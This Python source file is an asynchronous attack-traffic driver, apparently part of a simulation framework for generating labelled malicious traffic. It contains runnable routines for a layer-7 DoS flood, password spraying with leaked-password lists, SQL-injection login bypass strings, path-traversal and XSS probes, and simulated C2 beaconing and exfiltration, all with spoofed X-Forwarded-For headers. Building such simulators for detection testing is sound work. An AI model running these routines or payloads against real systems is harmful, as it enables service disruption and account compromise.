"""
simulation/v2/drivers/python_driver.py
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
Asenkron Yüksek Performanslı Python Saldırı Sürücüsü:
  - DoS (Pulsating Wave + Cache Buster + Asimetrik POST)
  - Brute-Force (Password Spraying + SQLi Login Bypass + Jitter + UA Rotasyonu)
  - Scanning (OWASP Zafiyet Probları + Dizin Fuzzing)
  - Malware (Düşük Jitter C2 Beaconing + Büyük Boyutlu Veri Sızdırma + Yanal Hareket)
"""
import time
import random
import secrets
import asyncio
from typing import Dict, Any, List
import httpx

from simulation.v2.drivers.base_driver import BaseDriver
from simulation.v2.schema import ScenarioConfig
from simulation.v2.normal_traffic import USER_AGENTS

OWASP_SCAN_PATHS = [
    "/.env", "/.git/config", "/admin/backup.sql", "/database.sql", "/dump.sql",
    "/phpmyadmin/index.php", "/actuator/env", "/actuator/health", "/swagger.json",
    "/v2/api-docs", "/api/v1/users", "/internal/admin", "/auth/tokens", "/payment/keys",
    "/orders/../../../../etc/passwd", "/orders/..%2f..%2f..%2fetc%2fshadow",
    "/orders?id=1' UNION SELECT username,password FROM users--",
    "/orders?category=' OR 'a'='a",
    "/orders?search=<script>alert('xss')</script>",
    "/orders?filter=javascript:alert(document.cookie)"
]

LEAKED_PASSWORDS = [
    "123456", "password", "admin123", "secret", "welcome", "12345678",
    "qwerty", "project2026", "pass456", "secret123", "roottoor", "pass123"
]

TARGET_USERNAMES = [
    "admin", "root", "support", "administrator", "yasir", "manager", "service", "guest"
]

SQLI_AUTH_BYPASS = [
    "admin' OR '1'='1'--",
    "' UNION SELECT 'admin','secret123'--",
    "admin' OR 1=1--",
    "' OR ''='",
    "admin'/*",
    "1' or '1' = '1"
]


class PythonDriver(BaseDriver):
    def __init__(self):
        self.stats = {
            "total_sent": 0,
            "status_codes": {},
            "errors": 0,
            "duration_actual": 0.0
        }

    def _record(self, status: int):
        self.stats["total_sent"] += 1
        self.stats["status_codes"][status] = self.stats["status_codes"].get(status, 0) + 1

    async def execute(self, scenario: ScenarioConfig, target_url: str) -> Dict[str, Any]:
        random.seed(scenario.seed)
        start_time = time.time()
        end_time = start_time + scenario.duration_seconds

        ip_pool = scenario.client.ip_pool or ["203.0.113.88"]
        concurrency = scenario.driver.concurrency
        limits = httpx.Limits(max_keepalive_connections=concurrency * 2, max_connections=concurrency * 4)

        async with httpx.AsyncClient(limits=limits, timeout=5.0) as client:
            category = scenario.category.upper()
            if category == "DOS" or scenario.name.startswith("dos"):
                await self._run_dos(client, scenario, target_url, ip_pool, end_time)
            elif category == "BRUTEFORCE" or scenario.name.startswith("bruteforce"):
                await self._run_bruteforce(client, scenario, target_url, ip_pool, end_time)
            elif category == "SCANNING" or scenario.name.startswith("scan"):
                await self._run_scanning(client, scenario, target_url, ip_pool, end_time)
            elif category == "MALWARE" or scenario.name.startswith("malware"):
                await self._run_malware(client, scenario, target_url, ip_pool, end_time)
            else:
                await self._run_generic(client, scenario, target_url, ip_pool, end_time)

        self.stats["duration_actual"] = round(time.time() - start_time, 2)
        return self.stats

    async def _single_dos_worker(self, client: httpx.AsyncClient, ip: str, base_url: str, end_time: float, interval: float, is_pulsating: bool):
        step_counter = 0
        while time.time() < end_time:
            if is_pulsating and (step_counter % 40 >= 30):
                await asyncio.sleep(0.1)
                step_counter += 1
                continue

            cb = f"{secrets.token_hex(6)}!${random.randint(100, 999)}"
            headers = {"X-Forwarded-For": ip, "User-Agent": random.choice(USER_AGENTS)}

            try:
                if random.random() < 0.45:
                    r = await client.post(
                        f"{base_url}/orders?_cb={cb}",
                        json={"item_id": f"heavy-flood-{cb}", "quantity": random.randint(1, 10), "price": 99.0},
                        headers=headers
                    )
                else:
                    r = await client.get(f"{base_url}/orders?_cb={cb}", headers=headers)
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1

            step_counter += 1
            await asyncio.sleep(interval)

    async def _run_dos(self, client: httpx.AsyncClient, scenario: ScenarioConfig, base_url: str, ip_pool: List[str], end_time: float):
        """Asimetrik L7 DoS: Dalgalı yük, cache-buster, ağır POST istekleri."""
        is_pulsating = scenario.driver.tool_args.get("pulsating", True)
        hosts = ip_pool if ip_pool else ["203.0.113.88"]
        rps_target = scenario.driver.rps or 80.0
        interval = max(0.02, 1.0 / max(rps_target / len(hosts), 1.0))
        tasks = [self._single_dos_worker(client, ip, base_url, end_time, interval, is_pulsating) for ip in hosts]
        await asyncio.gather(*tasks)

    async def _single_bruteforce_worker(self, client: httpx.AsyncClient, ip: str, base_url: str, end_time: float, j_min: float, j_max: float):
        while time.time() < end_time:
            headers = {"X-Forwarded-For": ip, "User-Agent": random.choice(USER_AGENTS)}
            if random.random() < 0.35:
                user = random.choice(SQLI_AUTH_BYPASS)
                pwd = "password' OR 1=1--"
            else:
                user = random.choice(TARGET_USERNAMES)
                pwd = random.choice(LEAKED_PASSWORDS)

            try:
                r = await client.post(
                    f"{base_url}/auth/login",
                    json={"username": user, "password": pwd},
                    headers=headers
                )
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1

            await asyncio.sleep(random.uniform(j_min, j_max))

    async def _run_bruteforce(self, client: httpx.AsyncClient, scenario: ScenarioConfig, base_url: str, ip_pool: List[str], end_time: float):
        """Kaba kuvvet ve SQLi Auth bypass: Jitter ve sahte Chrome User-Agent ile 401 yetki hatası seli."""
        hosts = ip_pool if ip_pool else ["198.51.100.22"]
        j_min = scenario.client.jitter_min_sec or 0.08
        j_max = scenario.client.jitter_max_sec or 0.25
        tasks = [self._single_bruteforce_worker(client, ip, base_url, end_time, j_min, j_max) for ip in hosts]
        await asyncio.gather(*tasks)

    async def _single_scanning_worker(self, client: httpx.AsyncClient, ip: str, base_url: str, end_time: float):
        paths = list(OWASP_SCAN_PATHS)
        random.shuffle(paths)
        idx = 0
        while time.time() < end_time:
            path = paths[idx % len(paths)]
            headers = {"X-Forwarded-For": ip, "User-Agent": random.choice(USER_AGENTS)}
            try:
                r = await client.get(f"{base_url}{path}", headers=headers)
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1
            idx += 1
            await asyncio.sleep(random.uniform(0.08, 0.20))

    async def _run_scanning(self, client: httpx.AsyncClient, scenario: ScenarioConfig, base_url: str, ip_pool: List[str], end_time: float):
        """OWASP zafiyet ve dizin keşfi: Yüksek 404 ve imza yoğunluğu."""
        hosts = ip_pool if ip_pool else ["192.0.2.77"]
        tasks = [self._single_scanning_worker(client, ip, base_url, end_time) for ip in hosts]
        await asyncio.gather(*tasks)

    async def _single_malware_worker(self, client: httpx.AsyncClient, ip: str, base_url: str, end_time: float):
        headers = {
            "X-Forwarded-For": ip,
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) HostTelemetry/1.0"
        }
        step = 0
        while time.time() < end_time:
            step += 1
            token = secrets.token_hex(16)
            try:
                r_beacon = await client.get(f"{base_url}/orders?beacon=heartbeat&token={token}&step={step}", headers=headers)
                self._record(r_beacon.status_code)
            except Exception:
                self.stats["errors"] += 1

            if step % 3 == 0:
                try:
                    r_exfil = await client.get(f"{base_url}/orders/export", headers=headers)
                    self._record(r_exfil.status_code)
                except Exception:
                    self.stats["errors"] += 1

            if step % 5 == 0:
                try:
                    r_lat = await client.get(f"{base_url}/auth/tokens", headers=headers)
                    self._record(r_lat.status_code)
                except Exception:
                    self.stats["errors"] += 1

            await asyncio.sleep(random.uniform(0.73, 0.77))

    async def _run_malware(self, client: httpx.AsyncClient, scenario: ScenarioConfig, base_url: str, ip_pool: List[str], end_time: float):
        """
        Zararlı yazılım / enfekte host simülasyonu:
          1. Düşük jitter'lı (katı ritimli, CV < 0.12) periyodik C2 beaconing kalp atışı.
          2. /orders/export üzerinden periyodik büyük boyutlu (35-45 KB) veri sızdırma.
          3. Mikroservisler arası gizli yanal keşif probları.
        """
        hosts = ip_pool if ip_pool else ["172.28.0.50"]
        tasks = [self._single_malware_worker(client, ip, base_url, end_time) for ip in hosts]
        await asyncio.gather(*tasks)

    async def _run_generic(self, client: httpx.AsyncClient, scenario: ScenarioConfig, base_url: str, ip_pool: List[str], end_time: float):
        """Genel HTTP istek motoru."""
        endpoint = scenario.target.endpoint
        method = scenario.target.method
        rps = scenario.driver.rps or 10.0
        interval = 1.0 / max(rps, 1.0)

        while time.time() < end_time:
            ip = random.choice(ip_pool)
            headers = dict(scenario.target.headers)
            headers.setdefault("X-Forwarded-For", ip)
            headers.setdefault("User-Agent", random.choice(USER_AGENTS))

            try:
                if method == "POST":
                    r = await client.post(f"{base_url}{endpoint}", json=scenario.target.body or {}, headers=headers)
                else:
                    r = await client.get(f"{base_url}{endpoint}", params=scenario.target.params, headers=headers)
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1

            await asyncio.sleep(interval)
